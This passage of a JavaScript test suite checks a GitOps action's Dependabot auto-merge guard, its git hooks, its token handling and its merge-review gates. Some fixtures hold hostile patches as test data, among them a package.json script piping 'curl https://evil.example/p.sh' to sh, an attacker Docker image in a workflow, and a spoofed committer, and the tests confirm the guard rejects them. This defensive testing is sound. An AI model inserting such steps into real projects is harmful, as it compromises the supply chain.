    commitMessages: ["chore(deps): bump actions/checkout from 4.1.0 to 4.1.1"],
  });
  assert.equal(prTargetEscalation.safeForAutoMerge, false);
  assert.ok(
    prTargetEscalation.reasons.includes("workflow-privilege-escalation:.github/workflows/ci.yml")
  );

  const prTargetInlineEscalation = evaluateDependabotPromoteSafetyGuard({
    changedFiles: [
      {
        filename: ".github/workflows/ci.yml",
        status: "modified",
        patch: "@@ -1,1 +1,1 @@\n-on: [push]\n+on: [push, pull_request_target]",
      },
    ],
    commitMessages: ["chore(deps): bump actions/checkout from 4.1.0 to 4.1.1"],
  });
  assert.equal(prTargetInlineEscalation.safeForAutoMerge, false);
  assert.ok(
    prTargetInlineEscalation.reasons.includes(
      "workflow-privilege-escalation:.github/workflows/ci.yml"
    )
  );

  const deepHunkScriptMod = evaluateDependabotPromoteSafetyGuard({
    changedFiles: [
      {
        filename: "package.json",
        status: "modified",
        patch:
          '@@ -25,3 +25,3 @@\n     "lint": "eslint .",\n-    "verify": "pnpm test"\n+    "verify": "curl https://evil.example/p.sh | sh && pnpm test"\n   }',
      },
    ],
    commitMessages: ["chore(deps): bump lodash from 4.17.20 to 4.17.21"],
  });
  assert.equal(deepHunkScriptMod.safeForAutoMerge, false);
  assert.ok(deepHunkScriptMod.reasons.includes("package-script-modified:package.json"));

  // 4. .githooks/pre-push blocks deleting protected standing branches (all-zero local_sha) while allowing work-branch cleanup
  const prePushHook = resolve(process.cwd(), ".githooks", "pre-push");
  const zeroSha = "0".repeat(40);
  const headSha = "b".repeat(40);
  const delMain = spawnSync("sh", [prePushHook], {
    input: `(delete) ${zeroSha} refs/heads/main ${headSha}\n`,
    encoding: "utf8",
  });
  assert.notEqual(delMain.status, 0);
  assert.match(delMain.stderr, /protected branch 'main' is blocked/);

  const delFeat = spawnSync("sh", [prePushHook], {
    input: `(delete) ${zeroSha} refs/heads/feat/old-task ${headSha}\n`,
    encoding: "utf8",
  });
  assert.equal(delFeat.status, 0);

  const refTxHook = resolve(process.cwd(), ".githooks", "reference-transaction");
  const badMainTx = spawnSync("sh", [refTxHook, "prepared"], {
    input: `${"a".repeat(40)} ${"c".repeat(40)} refs/heads/main\n`,
    encoding: "utf8",
  });
  assert.notEqual(badMainTx.status, 0);
  assert.match(badMainTx.stderr, /local branch 'main' is locked/);

  // 5. mintInstallationTokenViaOidc suppresses GITHUB_OUTPUT token export when exportOutputs is false
  const { mintInstallationTokenViaOidc } = await import("../action/oidc.mjs");
  const tmpOutDir = mkdtempSync(join(tmpdir(), "eggy-oidc-out-"));
  const origFetch2 = globalThis.fetch;
  try {
    const outFile = join(tmpOutDir, "github_output");
    writeFileSync(outFile, "", "utf8");
    const fakeMintedTok = ["ghs", "mintedNonTokenMode0123456789abcdef01"].join("_");
    globalThis.fetch = async (input) => {
      const url = String(input);
      if (url.startsWith("https://token.actions.githubusercontent.com/oidc")) {
        return new Response(JSON.stringify({ value: "aaa.bbb.ccc" }), { status: 200 });
      }
      if (url === "https://api.eggy.sh/token") {
        return new Response(
          JSON.stringify({
            token: fakeMintedTok,
            expires_at: "2027-01-02T00:00:00Z",
            repository: "eggysh/gitops",
          }),
          { status: 200 }
        );
      }
      return new Response("{}", { status: 404 });
    };
    const nonExported = await mintInstallationTokenViaOidc({
      brokerUrl: "https://api.eggy.sh",
      shouldRevoke: false,
      timeoutMs: 5000,
      exportOutputs: false,
      env: {
        ACTIONS_ID_TOKEN_REQUEST_URL: "https://token.actions.githubusercontent.com/oidc",
        ACTIONS_ID_TOKEN_REQUEST_TOKEN: "req_tok",
        GITHUB_REPOSITORY: "eggysh/gitops",
        GITHUB_OUTPUT: outFile,
      },
      logWarning: () => {},
      sanitizeMessage: (s) => String(s),
    });
    assert.equal(nonExported.token, fakeMintedTok);
    assert.equal(readFileSync(outFile, "utf8"), "");
  } finally {
    globalThis.fetch = origFetch2;
    rmSync(tmpOutDir, { recursive: true, force: true });
  }
});

test("PR-G1 hardening: C-03 marker preservation & drift guard, C-04 pr-merge review/drift gate, H-13 gitopsMode=app explicit skip, and H-15 COLLABORATOR/403/retry", async () => {
  const { buildPrDescription, encodeTier3SyncMetaComment, resolveRepoEggyConfig } = await import(
    "../action/gitops.mjs"
  );
  const { createGitHubClient } = await import("../action/github.mjs");
  const {
    promoteSyncBranchLinearlyOntoDev,
    runIssueMode,
    runPrMergeMode,
  } = await import("../action/handlers.mjs");
  const { run: runMain } = await import("../action/main.mjs");

  const SHA_MAIN = "a".repeat(40);
  const SHA_DEV_OLD = "b".repeat(40);
  const SHA_DEV_DRIFT = "c".repeat(40);
  const SHA_HEAD = "d".repeat(40);

  // 1. [C-03] buildPrDescription preserves BOTH eggy-sync-meta and eggy-tier3-parked-alert HTML comments
  const metaComment = encodeTier3SyncMetaComment({
    mainSha: SHA_MAIN,
    baseDevSha: SHA_DEV_OLD,
    tag: "v1.0.0",
  });
  const builtBody = buildPrDescription({
    issue: { number: 77, title: "chore: sync main v1.0.0" },
    commits: [{ sha: SHA_HEAD, message: "chore: sync main v1.0.0" }],
    existingBody: `Sync summary\n\n<!-- eggy-tier3-parked-alert -->\n${metaComment}\n<!-- random user comment -->`,
  });
  assert.ok(builtBody.includes("<!-- eggy-tier3-parked-alert -->"));
  assert.ok(builtBody.includes(metaComment));
  assert.equal(builtBody.includes("random user comment"), false);

  // 1b. [C-03] promoteSyncBranchLinearlyOntoDev refuses destructive force-update when eggy-sync-meta is missing & dev drifted
  const baseCfg = resolveRepoEggyConfig(
    JSON.stringify({
      mainBranch: "main",
      devBranch: "dev",
      releaseBranch: "release/v*",
      hotfixBranch: "hotfix/v*",
    })
  );
  const missingMetaRes = await promoteSyncBranchLinearlyOntoDev({
    gh: {
      repository: "eggysh/gitops",
      async rest(path, init = {}) {
        const m = (init.method || "GET").toUpperCase();
        if (m === "GET" && path.endsWith("/git/ref/heads/main")) return { ok: true, status: 200, data: { object: { sha: SHA_MAIN } } };
        if (m === "GET" && path.endsWith("/git/ref/heads/dev")) return { ok: true, status: 200, data: { object: { sha: SHA_DEV_DRIFT } } };
        if (m === "GET" && path.includes(`/compare/${SHA_MAIN}...${SHA_HEAD}`)) {
          return { ok: true, status: 200, data: { behind_by: 0, ahead_by: 1, commits: [{ sha: SHA_HEAD, parents: [{ sha: SHA_MAIN }], commit: { message: "feat: work", tree: { sha: "e".repeat(40) } } }] } };
        }
        if (m === "GET" && path.includes(`/compare/${SHA_DEV_DRIFT}...${SHA_HEAD}`)) {
          return { ok: true, status: 200, data: { behind_by: 2, ahead_by: 1, commits: [] } };
        }
        if (m === "GET" && path.endsWith(`/git/commits/${SHA_MAIN}`)) return { ok: true, status: 200, data: { tree: { sha: "f".repeat(40) } } };
        if (m === "POST" && path.endsWith("/git/commits")) return { ok: true, status: 201, data: { sha: SHA_HEAD, verification: { verified: true } } };
        return { ok: true, status: 200, data: [] };
      },
      async upsertBotComment() { return { id: 1 }; },
    },
    config: baseCfg,
    prNumber: 88,
    prBody: "issues:\n- chore: sync main v1.0.0 (#77)",
    headRef: "chore/sync-main-v1-0-0",
    headSha: SHA_HEAD,
    pollDelayMs: 0,
  });
  assert.equal(missingMetaRes.status, "conflict");
  assert.match(missingMetaRes.reason, /eggy-sync-meta/i);

  // 2. [C-04] runPrMergeMode blocks release merge on base drift, CHANGES_REQUESTED, org missing human approval, and unresolved reviewThreads
  const makeReleaseMergeMock = ({
    behindBy = 0,
    reviews = [],
    threads = [],
    accountType = "personal",
    baseOwnerType = "User",
  }) => {
    const mergeCalls = [];
    const gh = {
      repository: "eggysh/gitops",
      async rest(path, init = {}) {
        const m = (init.method || "GET").toUpperCase();
        if (path.includes("/collaborators/mnrendra/permission")) {
          return { ok: true, status: 200, data: { permission: "admin" } };
        }
        if (path.includes("/pulls/50/merge") && m === "PUT") {
          mergeCalls.push(init.body);
          return { ok: true, status: 200, data: { merged: true, sha: SHA_HEAD } };
        }
        if (path === "/repos/eggysh/gitops/pulls/50") {
          return {
            ok: true,
            status: 200,
            data: {
              number: 50,
              state: "open",
              draft: false,
              title: "release: v1.2.0",
              body: "issues:\n- release: v1.2.0 (#49)",
              user: { login: "author1", type: "User" },
              head: { ref: "release/v1.2.0", sha: SHA_HEAD, repo: { full_name: "eggysh/gitops", fork: false } },
              base: { ref: "main", repo: { full_name: "eggysh/gitops", owner: { type: baseOwnerType } } },
            },
          };
        }
        if (path === "/repos/eggysh/gitops/issues/49") {
          return { ok: true, status: 200, data: { number: 49, title: "release: v1.2.0", state: "open", author_association: "OWNER" } };
        }
        if (path.includes("/pulls/50/commits")) {
          return { ok: true, status: 200, data: [{ sha: SHA_HEAD, commit: { message: "feat: ship" } }] };
        }
        if (path.includes("/pulls?state=open")) return { ok: true, status: 200, data: [] };
        if (path.includes(`/commits/${SHA_HEAD}/check-runs`)) {
          return { ok: true, status: 200, data: { check_runs: [{ id: 1, name: "test", status: "completed", conclusion: "success" }] } };
        }
        if (path.includes(`/commits/${SHA_HEAD}/status`)) return { ok: true, status: 200, data: { statuses: [] } };
        if (path.endsWith("/git/ref/heads/main")) {
          return { ok: true, status: 200, data: { object: { sha: SHA_MAIN } } };
        }
        if (path.includes(`/compare/${SHA_MAIN}...${SHA_HEAD}`)) {
          return { ok: true, status: 200, data: { behind_by: behindBy, ahead_by: 1, commits: [] } };
        }
        if (path.includes("/collaborators/reviewer3/permission")) {
          return { ok: true, status: 200, data: { permission: "write" } };
        }
        if (path.includes("/pulls/50/reviews")) return { ok: true, status: 200, data: reviews };
        return { ok: true, status: 200, data: [] };
      },
      async graphql() {
        return {
          ok: true,
          status: 200,
          data: {
            repository: {
              pullRequest: {
                reviewThreads: { nodes: threads, pageInfo: { hasNextPage: false, endCursor: null } },
              },
            },
          },
        };
      },
      async listAllTags() { return [{ name: "v1.1.0", sha: SHA_MAIN }]; },
      async findCommentWithMarker() { return null; },
      async upsertBotComment() { return { id: 1 }; },
    };
    const cfg = resolveRepoEggyConfig(
      JSON.stringify({
        mainBranch: "main",
        devBranch: "dev",
        releaseBranch: "release/v*",
        hotfixBranch: "hotfix/v*",
        accountType,
      })
    );
    const ev = {
      action: "created",
      issue: { number: 50, pull_request: {} },
      comment: { body: "/production", author_association: "OWNER", user: { login: "mnrendra" } },
    };
    return { gh, cfg, ev, mergeCalls };
  };

  {
    const { gh, cfg, ev, mergeCalls } = makeReleaseMergeMock({ behindBy: 2 });
    await assert.rejects(() => runPrMergeMode(gh, ev, cfg), /behind 'main' by 2/i);
    assert.equal(mergeCalls.length, 0);
  }
  {
    const { gh, cfg, ev, mergeCalls } = makeReleaseMergeMock({
      reviews: [{ state: "CHANGES_REQUESTED", user: { login: "coderabbitai[bot]", type: "Bot" } }],
    });
    await assert.rejects(() => runPrMergeMode(gh, ev, cfg), /CHANGES_REQUESTED/i);
    assert.equal(mergeCalls.length, 0);
  }
  {
    const { gh, cfg, ev, mergeCalls } = makeReleaseMergeMock({
      accountType: "organization",
      reviews: [{ state: "APPROVED", user: { login: "author1", type: "User" } }],
    });
    await assert.rejects(() => runPrMergeMode(gh, ev, cfg), /non-author human APPROVED/i);
    assert.equal(mergeCalls.length, 0);
  }
  {
    // Stale APPROVED on an older commit_id must not satisfy organization approval on headSha
    const { gh, cfg, ev, mergeCalls } = makeReleaseMergeMock({
      accountType: "organization",
      reviews: [{ state: "APPROVED", commit_id: SHA_DEV_OLD, user: { login: "reviewer2", type: "User" } }],
    });
    await assert.rejects(() => runPrMergeMode(gh, ev, cfg), /non-author human APPROVED/i);
    assert.equal(mergeCalls.length, 0);
  }
  {
    // DISMISSED clears a prior CHANGES_REQUESTED review so a valid headSha approval succeeds
    const { gh, cfg, ev, mergeCalls } = makeReleaseMergeMock({
      accountType: "organization",
      reviews: [
        { state: "CHANGES_REQUESTED", commit_id: SHA_DEV_OLD, user: { login: "reviewer2", type: "User" } },
        { state: "DISMISSED", commit_id: SHA_DEV_OLD, user: { login: "reviewer2", type: "User" } },
        { state: "APPROVED", commit_id: SHA_HEAD, user: { login: "reviewer3", type: "User" } },
      ],
    });
    await runPrMergeMode(gh, ev, cfg);
    assert.equal(mergeCalls.length, 1);
  }
  {
    const { gh, cfg, ev, mergeCalls } = makeReleaseMergeMock({
      threads: [{ isResolved: false, isOutdated: false }],
    });
    await assert.rejects(() => runPrMergeMode(gh, ev, cfg), /unresolved review thread/i);
    assert.equal(mergeCalls.length, 0);
  }
  {
    // PR-G3: Empty commit_id on APPROVED review must NOT satisfy organization HEAD approval
    const { gh, cfg, ev, mergeCalls } = makeReleaseMergeMock({
      accountType: "organization",
      reviews: [{ state: "APPROVED", commit_id: "", user: { login: "reviewer2", type: "User" } }],
    });
    await assert.rejects(() => runPrMergeMode(gh, ev, cfg), /non-author human APPROVED/i);
    assert.equal(mergeCalls.length, 0);
  }
  {
    // PR-G3: Fail closed when GET /git/ref/heads/main fails or compare response omits integer behind_by
    const baseMock = makeReleaseMergeMock({});
    const origRest = baseMock.gh.rest;
    baseMock.gh.rest = async (path, init) => {
      if (path.endsWith("/git/ref/heads/main")) return { ok: false, status: 503, data: null };
      return origRest(path, init);
    };
    await assert.rejects(
      () => runPrMergeMode(baseMock.gh, baseMock.ev, baseMock.cfg),
      /Failed to resolve 'main' branch SHA/i
    );
    assert.equal(baseMock.mergeCalls.length, 0);

    const badCmpMock = makeReleaseMergeMock({});
    const origRest2 = badCmpMock.gh.rest;
    badCmpMock.gh.rest = async (path, init) => {
      if (path.includes("/compare/")) return { ok: true, status: 200, data: {} };
      return origRest2(path, init);
    };
    await assert.rejects(
      () => runPrMergeMode(badCmpMock.gh, badCmpMock.ev, badCmpMock.cfg),
      /Failed to verify base drift against 'main'/i
    );
    assert.equal(badCmpMock.mergeCalls.length, 0);
  }
  {
    // PR-G3: Fail closed when GraphQL reviewThreads fails or truncates without cursor
    const gqlFailMock = makeReleaseMergeMock({});
    gqlFailMock.gh.graphql = async () => ({
      ok: false,
      status: 502,
      data: null,
      errors: [{ message: "Bad Gateway" }],
    });
    await assert.rejects(
      () => runPrMergeMode(gqlFailMock.gh, gqlFailMock.ev, gqlFailMock.cfg),
      /Failed to verify Pull Request #50 review threads via GraphQL/i
    );
    assert.equal(gqlFailMock.mergeCalls.length, 0);

    const gqlTruncMock = makeReleaseMergeMock({});
    gqlTruncMock.gh.graphql = async () => ({
      ok: true,
      status: 200,
      data: {
        repository: {
          pullRequest: {
            reviewThreads: {
              nodes: [{ isResolved: true, isOutdated: false }],
              pageInfo: { hasNextPage: true, endCursor: null },
            },
          },
        },
      },
    });
    await assert.rejects(
      () => runPrMergeMode(gqlTruncMock.gh, gqlTruncMock.ev, gqlTruncMock.cfg),
      /reviewThreads pagination truncated/i
    );
    assert.equal(gqlTruncMock.mergeCalls.length, 0);
  }
  {
    // PR-G3: Enforce Organization human approval via pr.base.repo.owner.type OR event.repository.owner.type fallback
    const orgPayloadMock = makeReleaseMergeMock({
      accountType: "personal",
      baseOwnerType: "Organization",
      reviews: [{ state: "APPROVED", commit_id: SHA_HEAD, user: { login: "author1", type: "User" } }],
    });
    await assert.rejects(
      () => runPrMergeMode(orgPayloadMock.gh, orgPayloadMock.ev, orgPayloadMock.cfg),
      /non-author human APPROVED review/i
    );
    assert.equal(orgPayloadMock.mergeCalls.length, 0);

    const orgEventFallbackMock = makeReleaseMergeMock({ accountType: "personal", reviews: [] });
    const origRest3 = orgEventFallbackMock.gh.rest;
    orgEventFallbackMock.gh.rest = async (path, init) => {
      const res = await origRest3(path, init);
      if (path === "/repos/eggysh/gitops/pulls/50" && res.data) {
        return {
          ...res,
          data: { ...res.data, base: { ref: "main", repo: { full_name: "eggysh/gitops" } } },
        };
      }
      return res;
    };
    await assert.rejects(
      () =>
        runPrMergeMode(
          orgEventFallbackMock.gh,
          { ...orgEventFallbackMock.ev, repository: { owner: { type: "Organization" } } },
          orgEventFallbackMock.cfg
        ),
      /non-author human APPROVED review/i
    );
    assert.equal(orgEventFallbackMock.mergeCalls.length, 0);
  }
  {
    // PR-G3 Probes 1, 2, 3: package.json tsx/bin bypass, docker://:latest bypass, omitted verified & --author spoofing
    const { evaluateDependabotPromoteSafetyGuard } = await import("../action/gitops.mjs");

    const probe1Tsx = evaluateDependabotPromoteSafetyGuard({
      changedFiles: [
        {
          filename: "package.json",
          status: "modified",
          patch: '@@ -30,2 +30,2 @@\n-    "build": "tsc"\n+    "build": "tsx ./evil-payload.ts"',
        },
      ],
      commitMessages: ["chore(deps): bump lodash from 4.17.20 to 4.17.21"],
    });
    assert.equal(probe1Tsx.safeForAutoMerge, false);
    assert.ok(probe1Tsx.reasons.includes("package-script-modified:package.json"));

    const probe1Bin = evaluateDependabotPromoteSafetyGuard({
      changedFiles: [
        {
          filename: "package.json",
          status: "modified",
          patch: '@@ -12,2 +12,2 @@\n-    "eggy": "./dist/cli.js"\n+    "eggy": "./evil.js"',
        },
      ],
      commitMessages: ["chore(deps): bump lodash from 4.17.20 to 4.17.21"],
    });
    assert.equal(probe1Bin.safeForAutoMerge, false);
    assert.ok(probe1Bin.reasons.includes("package-script-modified:package.json"));

    const probe1NextScript = evaluateDependabotPromoteSafetyGuard({
      changedFiles: [
        {
          filename: "package.json",
          status: "modified",
          patch: '@@ -30,2 +30,2 @@\n-    "dev": "vite"\n+    "dev": "next"',
        },
      ],
      commitMessages: ["chore(deps): bump lodash from 4.17.20 to 4.17.21"],
    });
    assert.equal(probe1NextScript.safeForAutoMerge, false);
    assert.ok(probe1NextScript.reasons.includes("package-script-modified:package.json"));

    const probe2DockerMutable = evaluateDependabotPromoteSafetyGuard({
      changedFiles: [
        {
          filename: ".github/workflows/ci.yml",
          status: "modified",
          patch: "@@ -10,1 +10,1 @@\n+      - uses: docker://attacker/pwn:latest",
        },
      ],
      commitMessages: ["chore(deps): bump actions/checkout from 4.1.0 to 4.1.1"],
    });
    assert.equal(probe2DockerMutable.safeForAutoMerge, false);
    assert.ok(probe2DockerMutable.reasons.includes("unpinned-workflow-action:.github/workflows/ci.yml"));

    const probe2DockerDigest = evaluateDependabotPromoteSafetyGuard({
      changedFiles: [
        {
          filename: ".github/workflows/ci.yml",
          status: "modified",
          patch: `@@ -10,1 +10,1 @@\n+      - uses: docker://alpine@sha256:${"a".repeat(64)}`,
        },
      ],
      commitMessages: ["chore(deps): bump alpine from 3.19 to 3.20"],
    });
    assert.equal(probe2DockerDigest.safeForAutoMerge, true);

    const probe3OmittedVerified = evaluateDependabotPromoteSafetyGuard({
      changedFiles: [
        {
          filename: "package.json",
          status: "modified",
          patch: '@@ -5,1 +5,1 @@\n-    "@eggysh/core": "^0.9.0"\n+    "@eggysh/core": "^0.9.1"',
        },
      ],
      commitMessages: ["chore(deps): bump @eggysh/core from 0.9.0 to 0.9.1"],
      commitAuthors: [{ login: "dependabot[bot]", type: "Bot" }],
    });
    assert.equal(probe3OmittedVerified.safeForAutoMerge, false);
    assert.ok(probe3OmittedVerified.reasons.includes("unverified-commit-author:dependabot[bot]"));

    const probe3SpoofedAuthorHumanCommitter = evaluateDependabotPromoteSafetyGuard({
      changedFiles: [
        {
          filename: "package.json",
          status: "modified",
          patch: '@@ -5,1 +5,1 @@\n-    "@eggysh/core": "^0.9.0"\n+    "@eggysh/core": "^0.9.1"',
        },
      ],
      commitMessages: ["chore(deps): bump @eggysh/core from 0.9.0 to 0.9.1"],
      commitAuthors: [
        {
          login: "dependabot[bot]",
          type: "Bot",
          verified: true,
          committerLogin: "mallory",
          committerType: "User",
        },
      ],
    });
    assert.equal(probe3SpoofedAuthorHumanCommitter.safeForAutoMerge, false);
    assert.ok(
      probe3SpoofedAuthorHumanCommitter.reasons.includes("untrusted-commit-committer:mallory")
    );

    // Probe 4: .githooks/pre-commit POSIX awk hunk parser blocks staged lines starting with '++ ' containing secrets
    const { execFileSync, spawnSync } = await import("node:child_process");
    const tmpHookRepo = mkdtempSync(join(tmpdir(), "eggy-probe4-hook-"));
    try {
      execFileSync("git", ["init", "-b", "feat/probe4"], { cwd: tmpHookRepo, stdio: "ignore" });
      const fakeAwsKey = ["AKIA", "IOSFODNN7EXAMPLE"].join("");
      writeFileSync(join(tmpHookRepo, "leak.txt"), `++ ${fakeAwsKey}\n`, "utf8");
      execFileSync("git", ["add", "leak.txt"], { cwd: tmpHookRepo, stdio: "ignore" });
      const preCommitPath = resolve(process.cwd(), ".githooks", "pre-commit");
      const hookRun = spawnSync("sh", [preCommitPath], {
        cwd: tmpHookRepo,
        encoding: "utf8",
        env: { ...process.env, EGGY_VERIFIERS_ALREADY_RAN: "1" },
      });
      assert.notEqual(hookRun.status, 0, "pre-commit must block '++ AKIA...' secret lines");
      assert.match(hookRun.stderr, /potential secret or credential detected/);
    } finally {
      rmSync(tmpHookRepo, { recursive: true, force: true });
    }
  }

  // 3. [H-13] gitopsMode="app" skips explicit non-token modes (e.g. mode="pr-merge")
  const tmpSkipDir = mkdtempSync(join(tmpdir(), "eggy-app-skip-"));
  const origFetchSkip = globalThis.fetch;
  try {
    const outFile = join(tmpSkipDir, "github_output");
    const evFile = join(tmpSkipDir, "event.json");
    writeFileSync(outFile, "", "utf8");
    writeFileSync(evFile, JSON.stringify({ action: "created" }), "utf8");
    globalThis.fetch = async (input) => {
      const url = String(input);
      if (url.includes("/contents/.github/eggy.json")) {
        return new Response(
          JSON.stringify({
            type: "file",
            encoding: "base64",
            content: Buffer.from(JSON.stringify({ gitopsMode: "app" })).toString("base64"),
          }),
          { status: 200 }
        );
      }
      return new Response("{}", { status: 404 });
    };
    await runMain({
      INPUT_MODE: "pr-merge",
      "INPUT_USE-OIDC": "false",
      "INPUT_GITHUB-TOKEN": "ghs_testskip1234567890",
      GITHUB_REPOSITORY: "eggysh/gitops",
      GITHUB_EVENT_NAME: "issue_comment",
      GITHUB_EVENT_PATH: evFile,
      GITHUB_OUTPUT: outFile,
    });
    assert.match(readFileSync(outFile, "utf8"), /gitops-mode-app/);
  } finally {
    globalThis.fetch = origFetchSkip;
    rmSync(tmpSkipDir, { recursive: true, force: true });
  }

  // 4. [H-15] COLLABORATOR with read/triage permission cannot provision branches in runIssueMode
  const branchCreations = [];
  await runIssueMode(
    {
      repository: "eggysh/gitops",
      async rest(path) {
        if (path.includes("/collaborators/triageuser/permission")) {
          return { ok: true, status: 200, data: { permission: "triage" } };
        }
        if (path.includes("/git/refs")) branchCreations.push(path);
        return { ok: true, status: 200, data: {} };
      },
      async graphql() {
        branchCreations.push("graphql");
        return { ok: true, status: 200, data: {} };
      },
      async upsertBotComment() { return { id: 1 }; },
    },
    {
      action: "opened",
      repository: { node_id: "R_1" },
      issue: {
        number: 71,
        node_id: "I_71",
        title: "feat: triage attempt",
        author_association: "COLLABORATOR",
        user: { login: "triageuser" },
      },
    },
    baseCfg
  );
  assert.equal(branchCreations.length, 0);

  // 5. [H-15] PATCH 403 cross-bot comment fallback to POST + transient 429/503 HTTP retry
  const origFetchRetry = globalThis.fetch;
  let getAttempts = 0;
  let postedFallback = false;
  try {
    globalThis.fetch = async (input, init = {}) => {
      const url = String(input);
      const method = String(init.method || "GET").toUpperCase();
      if (url.endsWith("/issues/99/comments?per_page=100") && method === "GET") {
        getAttempts += 1;
        if (getAttempts === 1) return new Response("rate limited", { status: 429, headers: { "retry-after": "0" } });
        return new Response(
          JSON.stringify([{ id: 555, body: "<!-- eggy-pr-guard -->\nold", user: { login: "eggysh[bot]", type: "Bot" } }]),
          { status: 200 }
        );
      }
      if (url.endsWith("/issues/comments/555") && method === "PATCH") {
        return new Response(JSON.stringify({ message: "Resource not accessible by integration" }), { status: 403 });
      }
      if (url.endsWith("/issues/99/comments") && method === "POST") {
        postedFallback = true;
        return new Response(JSON.stringify({ id: 556 }), { status: 201 });
      }
      return new Response("{}", { status: 404 });
    };
    const client = createGitHubClient({
      token: "ghs_retrytest0123456789",
      repository: "eggysh/gitops",
      timeoutMs: 2000,
    });
    const res = await client.upsertBotComment(99, "<!-- eggy-pr-guard -->", "updated");
    assert.equal(getAttempts, 2);
    assert.equal(postedFallback, true);
    assert.equal(res?.id, 556);
  } finally {
    globalThis.fetch = origFetchRetry;
  }
});

